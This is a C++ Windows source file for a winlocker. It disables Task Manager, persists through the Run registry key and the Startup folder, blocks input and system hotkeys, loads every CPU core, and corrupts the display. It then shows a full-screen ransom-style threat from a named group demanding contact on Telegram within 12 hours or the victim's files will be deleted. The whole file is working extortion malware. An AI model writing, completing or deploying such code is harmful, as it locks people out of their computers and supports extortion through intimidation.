#define NOMINMAX
#include <windows.h>
#include <gdiplus.h>
#include <objbase.h>
#include <string>
#include <cwchar>
#include <vector>
#include <thread>
#include <atomic>
#include <shlobj.h>
#include <fstream>
#include <cstring>
#include <cctype>
#include <wincrypt.h>
#include <dwmapi.h>

#include "angel_data.h"

#pragma comment(lib, "gdiplus.lib")
#pragma comment(lib, "ole32.lib")
#pragma comment(lib, "crypt32.lib")
#pragma comment(lib, "advapi32.lib")
#pragma comment(lib, "shell32.lib")
#pragma comment(lib, "dwmapi.lib")

using namespace Gdiplus;

HWND hMainWnd, hEdit, hBtn;
int secondsLeft = 43200;
bool unlocked = false;
HHOOK hKeyboardHook;
std::atomic<bool> glitchRunning(true);
std::vector<std::thread> stressThreads;

int phase = 0;
ULONGLONG phaseStart = 0;
int glitchFrame = 0;

GdiplusStartupInput gdiplusStartupInput;
ULONG_PTR gdiplusToken;
Image* angelImage = nullptr;

const wchar_t* regPath = L"Software\\Microsoft\\Windows\\CurrentVersion\\Run";
const wchar_t* appName = L"SharkProjectV2";

std::string SanitizeBase64(const std::string& s) {
    std::string out;
    for (char c : s) {
        if (isalnum((unsigned char)c) || c == '+' || c == '/' || c == '=') out += c;
    }
    return out;
}

void LoadImageFromBase64(const std::string& raw) {
    std::string b64 = SanitizeBase64(raw);
    if (b64.empty()) return;
    DWORD sz = 0;
    if (!CryptStringToBinaryA(b64.c_str(), 0, CRYPT_STRING_BASE64, NULL, &sz, NULL, NULL)) return;
    std::vector<BYTE> data(sz);
    if (!CryptStringToBinaryA(b64.c_str(), 0, CRYPT_STRING_BASE64, data.data(), &sz, NULL, NULL)) return;
    HGLOBAL hMem = GlobalAlloc(GMEM_MOVEABLE, data.size());
    if (!hMem) return;
    void* pMem = GlobalLock(hMem);
    memcpy(pMem, data.data(), data.size());
    GlobalUnlock(hMem);
    IStream* stream = NULL;
    if (SUCCEEDED(CreateStreamOnHGlobal(hMem, TRUE, &stream)) && stream) {
        angelImage = Image::FromStream(stream);
        stream->Release();
    }
}

LRESULT CALLBACK LowLevelKeyboardProc(int nCode, WPARAM wParam, LPARAM lParam) {
    if (nCode == HC_ACTION) {
        KBDLLHOOKSTRUCT* pKey = (KBDLLHOOKSTRUCT*)lParam;
        if (wParam == WM_KEYDOWN || wParam == WM_SYSKEYDOWN) {
            if (pKey->vkCode == VK_LWIN || pKey->vkCode == VK_RWIN) return 1;
            if (pKey->vkCode == VK_TAB && (GetAsyncKeyState(VK_MENU) & 0x8000)) return 1;
            if (pKey->vkCode == VK_F4 && (GetAsyncKeyState(VK_MENU) & 0x8000)) return 1;
            if (pKey->vkCode == VK_ESCAPE && (GetAsyncKeyState(VK_CONTROL) & 0x8000)) return 1;
        }
    }
    return CallNextHookEx(hKeyboardHook, nCode, wParam, lParam);
}

void DisableTaskManager() {
    HKEY hKey;
    if (RegOpenKeyExW(HKEY_CURRENT_USER, L"Software\\Microsoft\\Windows\\CurrentVersion\\Policies\\System", 0, KEY_SET_VALUE, &hKey) == ERROR_SUCCESS) {
        DWORD val = 1;
        RegSetValueExW(hKey, L"DisableTaskMgr", 0, REG_DWORD, (const BYTE*)&val, sizeof(val));
        RegCloseKey(hKey);
    }
}

void EnableTaskManager() {
    HKEY hKey;
    if (RegOpenKeyExW(HKEY_CURRENT_USER, L"Software\\Microsoft\\Windows\\CurrentVersion\\Policies\\System", 0, KEY_SET_VALUE, &hKey) == ERROR_SUCCESS) {
        DWORD val = 0;
        RegSetValueExW(hKey, L"DisableTaskMgr", 0, REG_DWORD, (const BYTE*)&val, sizeof(val));
        RegCloseKey(hKey);
    }
}

void AddToStartup() {
    HKEY hKey;
    if (RegOpenKeyExW(HKEY_CURRENT_USER, regPath, 0, KEY_SET_VALUE, &hKey) == ERROR_SUCCESS) {
        wchar_t path[MAX_PATH];
        GetModuleFileNameW(NULL, path, MAX_PATH);
        RegSetValueExW(hKey, appName, 0, REG_SZ, (const BYTE*)path, (wcslen(path) + 1) * sizeof(wchar_t));
        RegCloseKey(hKey);
    }
    wchar_t startupPath[MAX_PATH];
    if (SUCCEEDED(SHGetFolderPathW(NULL, CSIDL_STARTUP, NULL, 0, startupPath))) {
        wchar_t selfPath[MAX_PATH];
        GetModuleFileNameW(NULL, selfPath, MAX_PATH);
        std::wstring destPath = std::wstring(startupPath) + L"\\" + appName + L".exe";
        CopyFileW(selfPath, destPath.c_str(), FALSE);
    }
}

void RemoveFromStartup() {
    HKEY hKey;
    if (RegOpenKeyExW(HKEY_CURRENT_USER, regPath, 0, KEY_SET_VALUE, &hKey) == ERROR_SUCCESS) {
        RegDeleteValueW(hKey, appName);
        RegCloseKey(hKey);
    }
    wchar_t startupPath[MAX_PATH];
    if (SUCCEEDED(SHGetFolderPathW(NULL, CSIDL_STARTUP, NULL, 0, startupPath))) {
        std::wstring destPath = std::wstring(startupPath) + L"\\" + appName + L".exe";
        DeleteFileW(destPath.c_str());
    }
}

void BurnCPU() {
    volatile unsigned long long x = 1;
    while (glitchRunning) {
        for (int i = 0; i < 100000; i++) x = x * 1664525 + 1013904223;
        Sleep(1);
    }
}

void StartGlitchThread(HWND hwnd) {
    int cores = std::thread::hardware_concurrency();
    if (cores < 1) cores = 4;
    for (int i = 0; i < cores; i++) stressThreads.emplace_back(BurnCPU);

    std::thread([hwnd]() {
        HDC hdc = GetDC(NULL);
        int sw = GetSystemMetrics(SM_CXSCREEN);
        int sh = GetSystemMetrics(SM_CYSCREEN);
        ULONGLONG start = GetTickCount64();

        while (glitchRunning && GetTickCount64() - start < 8000) {
            glitchFrame++;
            // 1. Горизонтальные полосы (сдвиг) — рабочий стол "течет"
            for (int i = 0; i < 5; i++) {
                int y = rand() % sh;
                int h = 20 + rand() % 60;
                int dx = (rand() % 100) - 50; // небольшой сдвиг, чтобы было видно стол
                BitBlt(hdc, dx, y, sw, h, hdc, 0, y, SRCCOPY);
            }

            // 2. Легкое искажение (инверсия только маленьких областей)
            for (int i = 0; i < 3; i++) {
                int x = rand() % sw;
                int y = rand() % sh;
                int w = 50 + rand() % 150;
                int h = 20 + rand() % 80;
                BitBlt(hdc, x, y, w, h, hdc, x, y, NOTSRCCOPY);
            }

            // 3. Растяжение по горизонтали (эффект глитча)
            for (int i = 0; i < 2; i++) {
                int y = rand() % sh;
                StretchBlt(hdc, 0, y, sw, 30, hdc, 0, y, sw / 2, 30, SRCCOPY);
            }

            // 4. Красные/белые вспышки (короткие)
            if (glitchFrame % 6 == 0) {
                HBRUSH br = CreateSolidBrush(RGB(200, 0, 0));
                RECT r = { rand() % sw, rand() % sh, rand() % sw, rand() % sh };
                FillRect(hdc, &r, br);
                DeleteObject(br);
            }

            // 5. Дрожание всего экрана (очень маленькое)
            if (glitchFrame % 8 == 0) {
                BitBlt(hdc, (rand() % 6) - 3, (rand() % 6) - 3, sw, sh, hdc, 0, 0, SRCCOPY);
            }

            // 6. Само окно винлокера тоже дрожит/смещается
            if (hwnd) {
                RECT wr;
                GetWindowRect(hwnd, &wr);
                int wx = (rand() % 10) - 5;
                int wy = (rand() % 10) - 5;
                SetWindowPos(hwnd, HWND_TOPMOST, wx, wy, wr.right - wr.left, wr.bottom - wr.top, SWP_NOACTIVATE | SWP_NOSIZE);
            }

            Sleep(40);
        }

        ReleaseDC(NULL, hdc);
        glitchRunning = false;
        for (auto& t : stressThreads) if (t.joinable()) t.join();
        stressThreads.clear();

        // После глитча убираем прозрачность
        if (hwnd) {
            LONG_PTR exStyle = GetWindowLongPtrW(hwnd, GWL_EXSTYLE);
            exStyle &= ~WS_EX_LAYERED;
            SetWindowLongPtrW(hwnd, GWL_EXSTYLE, exStyle);
            SetWindowPos(hwnd, HWND_TOPMOST, 0, 0, sw, sh, SWP_NOACTIVATE | SWP_SHOWWINDOW);
        }
    }).detach();
}

LRESULT CALLBACK WndProc(HWND hwnd, UINT msg, WPARAM wParam, LPARAM lParam) {
    switch (msg) {
    case WM_CREATE: {
        hEdit = CreateWindowW(L"EDIT", L"", WS_CHILD | WS_BORDER | ES_PASSWORD | ES_CENTER, 0, 0, 0, 0, hwnd, (HMENU)2, NULL, NULL);
        hBtn = CreateWindowW(L"BUTTON", L"Разблокировать", WS_CHILD | BS_PUSHBUTTON, 0, 0, 0, 0, hwnd, (HMENU)1, NULL, NULL);

        HFONT hFontSmall = CreateFontW(20, 0, 0, 0, FW_NORMAL, FALSE, FALSE, FALSE, DEFAULT_CHARSET, OUT_DEFAULT_PRECIS, CLIP_DEFAULT_PRECIS, CLEARTYPE_QUALITY, DEFAULT_PITCH | FF_DONTCARE, L"Consolas");
        HFONT hFontBtn = CreateFontW(20, 0, 0, 0, FW_BOLD, FALSE, FALSE, FALSE, DEFAULT_CHARSET, OUT_DEFAULT_PRECIS, CLIP_DEFAULT_PRECIS, CLEARTYPE_QUALITY, DEFAULT_PITCH | FF_DONTCARE, L"Segoe UI");
        SendMessage(hEdit, WM_SETFONT, (WPARAM)hFontSmall, TRUE);
        SendMessage(hBtn, WM_SETFONT, (WPARAM)hFontBtn, TRUE);

        LoadImageFromBase64(angel_base64_data);

        DisableTaskManager();
        AddToStartup();
        hKeyboardHook = SetWindowsHookExW(WH_KEYBOARD_LL, LowLevelKeyboardProc, GetModuleHandle(NULL), 0);

        phase = 0;
        phaseStart = GetTickCount64();
        SetTimer(hwnd, 1, 100, NULL);
        SetTimer(hwnd, 2, 1000, NULL);
        break;
    }
    case WM_SIZE: {
        int w = LOWORD(lParam), h = HIWORD(lParam);
        SetWindowPos(hEdit, NULL, w/2 - 200, h/2 + 40, 400, 40, SWP_NOZORDER);
        SetWindowPos(hBtn, NULL, w/2 - 120, h/2 + 100, 240, 45, SWP_NOZORDER);
        break;
    }
    case WM_TIMER: {
        if (wParam == 1) {
            ULONGLONG elapsed = GetTickCount64() - phaseStart;
            if (phase == 0 && elapsed >= 8000) {
                phase = 1;
                phaseStart = GetTickCount64();
            } else if (phase == 1 && elapsed >= 5000) {
                phase = 2;
                phaseStart = GetTickCount64();
                ShowWindow(hEdit, SW_SHOW);
                ShowWindow(hBtn, SW_SHOW);
                SetFocus(hEdit);
            }
            InvalidateRect(hwnd, NULL, TRUE);
        }
        if (wParam == 2 && phase == 2 && secondsLeft > 0) {
            secondsLeft--;
            InvalidateRect(hwnd, NULL, TRUE);
        }
        break;
    }
    case WM_PAINT: {
        PAINTSTRUCT ps;
        HDC hdc = BeginPaint(hwnd, &ps);
        RECT rect;
        GetClientRect(hwnd, &rect);

        if (phase == 0) {
            // В фазе глитча окно почти прозрачно (виден рабочий стол)
            SetBkMode(hdc, TRANSPARENT);
            // Ничего не рисуем, фон прозрачный
        } else if (phase == 1) {
            FillRect(hdc, &rect, (HBRUSH)GetStockObject(BLACK_BRUSH));
            SetBkMode(hdc, TRANSPARENT);
            if (angelImage) {
                Graphics g(hdc);
                int cx = rect.right / 2;
                int cy = rect.bottom / 2;
                int iw = angelImage->GetWidth();
                int ih = angelImage->GetHeight();
                float scale = 1.0f;
                int maxH = rect.bottom - 80;
                if (ih > maxH) { scale = (float)maxH / ih; iw = (int)(iw * scale); ih = maxH; }
                g.DrawImage(angelImage, cx - iw/2, cy - ih/2, iw, ih);
            }
        } else if (phase == 2) {
            FillRect(hdc, &rect, (HBRUSH)GetStockObject(BLACK_BRUSH));
            SetBkMode(hdc, TRANSPARENT);
            SetTextColor(hdc, RGB(255, 255, 255));

            HFONT hFontTitle = CreateFontW(32, 0, 0, 0, FW_BOLD, FALSE, FALSE, FALSE, DEFAULT_CHARSET, OUT_DEFAULT_PRECIS, CLIP_DEFAULT_PRECIS, CLEARTYPE_QUALITY, DEFAULT_PITCH | FF_DONTCARE, L"Segoe UI");
            SelectObject(hdc, hFontTitle);
            RECT tr = { 0, rect.bottom/2 - 220, rect.right, rect.bottom/2 - 170 };
            DrawTextW(hdc, L"Ваш Windows заблокирован !", -1, &tr, DT_CENTER | DT_VCENTER | DT_SINGLELINE);
            DeleteObject(hFontTitle);

            HFONT hFontBody = CreateFontW(20, 0, 0, 0, FW_NORMAL, FALSE, FALSE, FALSE, DEFAULT_CHARSET, OUT_DEFAULT_PRECIS, CLIP_DEFAULT_PRECIS, CLEARTYPE_QUALITY, DEFAULT_PITCH | FF_DONTCARE, L"Segoe UI");
            SelectObject(hdc, hFontBody);
            RECT br = { rect.right/2 - 450, rect.bottom/2 - 160, rect.right/2 + 450, rect.bottom/2 - 60 };
            DrawTextW(hdc, L"Группировка \"Святой Молот\". У вас есть 12 часов на то чтобы написать в телеграм @erajoker, иначе все ваши данные и файлы будут удалены, а программа критически сломана !", -1, &br, DT_CENTER | DT_WORDBREAK);
            DeleteObject(hFontBody);

            HFONT hFontTimer = CreateFontW(28, 0, 0, 0, FW_BOLD, FALSE, FALSE, FALSE, DEFAULT_CHARSET, OUT_DEFAULT_PRECIS, CLIP_DEFAULT_PRECIS, CLEARTYPE_QUALITY, FIXED_PITCH | FF_DONTCARE, L"Consolas");
            SelectObject(hdc, hFontTimer);
            int h = secondsLeft / 3600, m = (secondsLeft % 3600) / 60, s = secondsLeft % 60;
            wchar_t buf[64];
            swprintf_s(buf, 64, L"Осталось: %02d:%02d:%02d", h, m, s);
            RECT trm = { 0, rect.bottom/2 - 30, rect.right, rect.bottom/2 + 10 };
            DrawTextW(hdc, buf, -1, &trm, DT_CENTER | DT_VCENTER | DT_SINGLELINE);
            DeleteObject(hFontTimer);
        }
        EndPaint(hwnd, &ps);
        break;
    }
    case WM_COMMAND: {
        if (LOWORD(wParam) == 1) {
            wchar_t buf[64];
            GetWindowTextW(hEdit, buf, 64);
            if (wcscmp(buf, L"123") == 0) {
                unlocked = true;
                BlockInput(FALSE);
                EnableTaskManager();
                RemoveFromStartup();
                UnhookWindowsHookEx(hKeyboardHook);
                DestroyWindow(hwnd);
                ExitWindowsEx(EWX_REBOOT | EWX_FORCE, 0);
            } else {
                SetWindowTextW(hEdit, L"");
            }
        }
        break;
    }
    case WM_KEYDOWN: {
        if (wParam == VK_RETURN) {
            wchar_t buf[64];
            GetWindowTextW(hEdit, buf, 64);
            if (wcscmp(buf, L"123") == 0) {
                unlocked = true;
                BlockInput(FALSE);
                EnableTaskManager();
                RemoveFromStartup();
                UnhookWindowsHookEx(hKeyboardHook);
                DestroyWindow(hwnd);
                ExitWindowsEx(EWX_REBOOT | EWX_FORCE, 0);
            } else {
                SetWindowTextW(hEdit, L"");
            }
            return 0;
        }
        break;
    }
    case WM_CLOSE: {
        if (!unlocked) return 0;
        break;
    }
    case WM_DESTROY: {
        if (angelImage) delete angelImage;
        GdiplusShutdown(gdiplusToken);
        EnableTaskManager();
        UnhookWindowsHookEx(hKeyboardHook);
        PostQuitMessage(0);
        break;
    }
    }
    return DefWindowProcW(hwnd, msg, wParam, lParam);
}

int WINAPI WinMain(HINSTANCE hInstance, HINSTANCE hPrevInstance, LPSTR lpCmdLine, int nCmdShow) {
    GdiplusStartup(&gdiplusToken, &gdiplusStartupInput, NULL);

    WNDCLASSW wc = {0};
    wc.lpfnWndProc = WndProc;
    wc.hInstance = hInstance;
    wc.hbrBackground = (HBRUSH)GetStockObject(BLACK_BRUSH);
    wc.lpszClassName = L"LockWindow";
    wc.hCursor = LoadCursor(NULL, IDC_ARROW);
    RegisterClassW(&wc);

    hMainWnd = CreateWindowExW(
        WS_EX_TOPMOST | WS_EX_TOOLWINDOW | WS_EX_LAYERED,
        L"LockWindow", L"Windows Security",
        WS_POPUP | WS_VISIBLE,
        0, 0, GetSystemMetrics(SM_CXSCREEN), GetSystemMetrics(SM_CYSCREEN),
        NULL, NULL, hInstance, NULL
    );

    // Прозрачность окна на фазе глитча (чтобы видеть рабочий стол)
    SetLayeredWindowAttributes(hMainWnd, 0, 40, LWA_ALPHA);

    // Запускаем глитч и нагрузку
    StartGlitchThread(hMainWnd);

    // Через 8 секунд окно снова станет непрозрачным (обработка в потоке)

    BlockInput(TRUE);

    MSG msg;
    while (GetMessage(&msg, NULL, 0, 0)) {
        TranslateMessage(&msg);
        DispatchMessage(&msg);
    }
    return 0;
}
